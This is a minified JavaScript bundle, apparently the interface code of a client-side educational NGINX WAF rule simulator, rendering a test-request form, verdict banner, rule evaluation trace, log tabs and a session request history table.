`,(0,d.jsx)(`code`,{className:`nws-mono`,children:`$request_body`})]}),(0,d.jsx)(`textarea`,{id:`nws-body`,className:`nws-textarea nws-mono`,rows:3,placeholder:`{"username":"alice","comment":"hello"}`,value:_.body,onChange:e=>x(t=>({...t,body:e.target.value}))})]}),(0,d.jsxs)(`button`,{type:`button`,className:`nws-btn nws-btn-primary`,onClick:()=>j(_),children:[(0,d.jsx)(s,{size:14}),`Test Request`]})]})]})]}),(0,d.jsxs)(`section`,{className:`nws-panel`,children:[(0,d.jsxs)(`div`,{className:`nws-verdict-banner${I?` ${I}`:``}`,children:[(0,d.jsxs)(`div`,{className:`nws-verdict-left`,children:[(0,d.jsx)(`div`,{className:`nws-verdict-icon`,children:S?S.blocked?(0,d.jsx)(r,{size:20}):(0,d.jsx)(i,{size:20}):(0,d.jsx)(a,{size:20})}),(0,d.jsxs)(`div`,{children:[(0,d.jsx)(`div`,{className:`nws-verdict-title`,children:S?S.blocked?`BLOCKED ${S.statusCode} ${S.statusLabel}`:`ALLOWED 200 OK`:`Ready to Evaluate`}),(0,d.jsx)(`div`,{className:`nws-verdict-subtitle`,children:S?S.blocked&&S.matchedRule?`Triggered line ${S.matchedRule.line} inspecting ${S.matchedVar}${S.matchedRule.description?` — ${S.matchedRule.description}`:`.`}`:`Passed all ${O.length} active WAF rule${O.length===1?``:`s`}.`:`Click "Test Request" or select a scenario preset to inspect how the WAF evaluates it.`})]})]}),(0,d.jsx)(`div`,{className:`nws-verdict-pill nws-mono`,children:S?S.blocked?`DENY ${S.statusCode}`:`ALLOW 200`:`IDLE`})]}),(0,d.jsxs)(`div`,{className:`nws-results-grid`,children:[(0,d.jsxs)(`div`,{className:`nws-trace-pane`,children:[(0,d.jsxs)(`div`,{className:`nws-section-heading`,children:[(0,d.jsx)(`h3`,{children:`Rule Evaluation Trace`}),(0,d.jsx)(`span`,{className:`nws-meta-mono nws-mono`,children:S?`${S.elapsed} ms`:`0.00 ms`})]}),S?(0,d.jsxs)(d.Fragment,{children:[S.blocked&&S.matchedRule&&(0,d.jsxs)(`div`,{className:`nws-match-card`,children:[(0,d.jsxs)(`div`,{className:`nws-match-card-head`,children:[(0,d.jsxs)(`strong`,{children:[`Matched Rule (Line `,S.matchedRule.line,`)`]}),(0,d.jsxs)(`span`,{className:`nws-rule-badge nws-mono`,children:[`Var: `,S.matchedVar]})]}),S.matchedRule.description&&(0,d.jsx)(`div`,{className:`nws-match-desc`,children:S.matchedRule.description}),(0,d.jsx)(`div`,{className:`nws-code-box nws-mono`,children:S.matchedRule.raw}),(0,d.jsx)(`div`,{className:`nws-meta-mono nws-mono`,children:`Inspected input (matched substring highlighted):`}),(0,d.jsx)(`div`,{className:`nws-code-box nws-mono`,children:b(S.matchedValue,S.matchIndex,S.matchLength)})]}),S.trace.length===0?(0,d.jsx)(`div`,{className:`nws-meta-mono nws-mono`,children:`No rules configured. Request allowed by default.`}):(0,d.jsx)(`div`,{className:`nws-trace-list`,children:S.trace.map((e,t)=>{let n=e.kind===`block`?`✕`:e.kind===`allow`?`✓`:`·`;return(0,d.jsxs)(`div`,{className:`nws-trace-item nws-mono ${e.kind}`,children:[(0,d.jsx)(`span`,{children:n}),(0,d.jsxs)(`span`,{className:`nws-trace-line`,children:[`L`,e.rule.line]}),(0,d.jsx)(`span`,{className:`nws-trace-msg`,children:e.text})]},t)})})]}):(0,d.jsx)(`div`,{className:`nws-meta-mono nws-mono`,children:`No request evaluated yet.`})]}),(0,d.jsxs)(`div`,{className:`nws-logs-pane`,children:[(0,d.jsxs)(`div`,{className:`nws-tabs`,children:[(0,d.jsx)(`button`,{type:`button`,className:`nws-tab-btn nws-mono${w===`access`?` active`:``}`,onClick:()=>T(`access`),children:`access.log`}),(0,d.jsx)(`button`,{type:`button`,className:`nws-tab-btn nws-mono${w===`error`?` active err`:``}`,onClick:()=>T(`error`),children:`error.log`})]}),w===`access`?(0,d.jsx)(`pre`,{className:`nws-log-pre nws-mono`,children:S?S.accessLog:`-- waiting for request --`}):(0,d.jsx)(`pre`,{className:`nws-log-pre nws-mono err-log`,children:S?S.errorLog:`-- no errors recorded --`})]})]})]}),(0,d.jsxs)(`section`,{className:`nws-panel`,children:[(0,d.jsxs)(`div`,{className:`nws-panel-header`,children:[(0,d.jsxs)(`div`,{className:`nws-panel-title`,children:[(0,d.jsx)(`span`,{children:`Session Request History`}),(0,d.jsx)(`span`,{className:`nws-rule-badge nws-mono`,children:E.length})]}),(0,d.jsxs)(`button`,{type:`button`,className:`nws-chip ghost`,onClick:()=>D([]),children:[(0,d.jsx)(l,{size:12}),`Clear History`]})]}),(0,d.jsx)(`div`,{className:`nws-table-wrap`,children:(0,d.jsxs)(`table`,{className:`nws-table`,children:[(0,d.jsx)(`thead`,{children:(0,d.jsxs)(`tr`,{children:[(0,d.jsx)(`th`,{children:`Time`}),(0,d.jsx)(`th`,{children:`Method`}),(0,d.jsx)(`th`,{children:`Source IP`}),(0,d.jsx)(`th`,{children:`URI & Query`}),(0,d.jsx)(`th`,{children:`Verdict`}),(0,d.jsx)(`th`,{children:`Matched Rule`})]})}),(0,d.jsx)(`tbody`,{children:E.length===0?(0,d.jsx)(`tr`,{className:`nws-empty-row`,children:(0,d.jsx)(`td`,{colSpan:6,children:`No requests tested in this session yet. Click any future row to reload its inputs.`})}):E.map((e,t)=>(0,d.jsxs)(`tr`,{onClick:()=>N(e),children:[(0,d.jsx)(`td`,{children:e.time}),(0,d.jsx)(`td`,{className:`nws-method-cell`,children:e.method}),(0,d.jsx)(`td`,{children:e.ip}),(0,d.jsx)(`td`,{className:`nws-uri-cell`,title:e.fullRequestUri,children:e.fullRequestUri}),(0,d.jsx)(`td`,{children:(0,d.jsx)(`span`,{className:`nws-verdict-tag ${e.blocked?`block`:`allow`}`,children:e.blocked?`${e.statusCode} BLOCKED`:`200 OK`})}),(0,d.jsx)(`td`,{children:e.ruleSummary})]},`${e.time}-${t}`))})]})})]}),(0,d.jsx)(`footer`,{className:`nws-disclaimer`,children:`NGINX is a registered trademark of F5, Inc. This simulator is an independent, client-side educational and testing tool and is not affiliated with, endorsed by, or sponsored by F5, Inc.`})]})}export{x as default};